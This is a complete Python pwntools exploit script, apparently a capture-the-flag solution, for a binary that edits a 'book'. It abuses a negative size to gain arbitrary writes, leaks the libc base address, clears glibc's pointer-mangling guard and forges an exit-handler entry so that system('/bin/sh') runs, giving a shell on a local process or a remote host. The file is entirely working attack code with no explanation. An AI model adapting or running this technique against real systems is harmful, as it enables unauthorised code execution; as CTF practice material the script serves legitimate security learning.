from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)
_arch = 64

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

rol = lambda val, r_bits, max_bits: \
    (val << r_bits%max_bits) & (2**max_bits-1) | \
    ((val & (2**max_bits-1)) >> (max_bits-(r_bits%max_bits)))

def encrypt(v, key):
    return p(rol(v ^ key, 0x11, 64))

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _edit(_size, payload):
    _sendline(b'> ', b'1')
    _sendline(b'want to edit: ', str(_size).encode())
    _send(b'What do you want to edit: ', payload)

def _view():
    _sendline(b'> ', b'2')

def main():
    _sendline(b'will your book be: ', str(-1).encode())
    _edit(0x404030, p(0x404020))
    _view()
    chall.recvuntil(b'Here is your book: ')
    libc.address = int.from_bytes(chall.recvline()[:-1], 'little') - 0x2038e0
    log.info(f"Libc: {hex(libc.address)}")
    _edit(0x10, p(libc.address - 0x2890 - 0x404000))
    _edit(0x404000, p(0))
    onexit_fun = p(0) + p(1) + p(4) + encrypt(libc.sym['system'], 0) + p(next(libc.search(b'/bin/sh\x00'))) + p(0)
    chall.sendline()
    _edit(0x207850 + 0x404000, onexit_fun)
    chall.sendline()
    check()

if __name__ == "__main__":
    main()
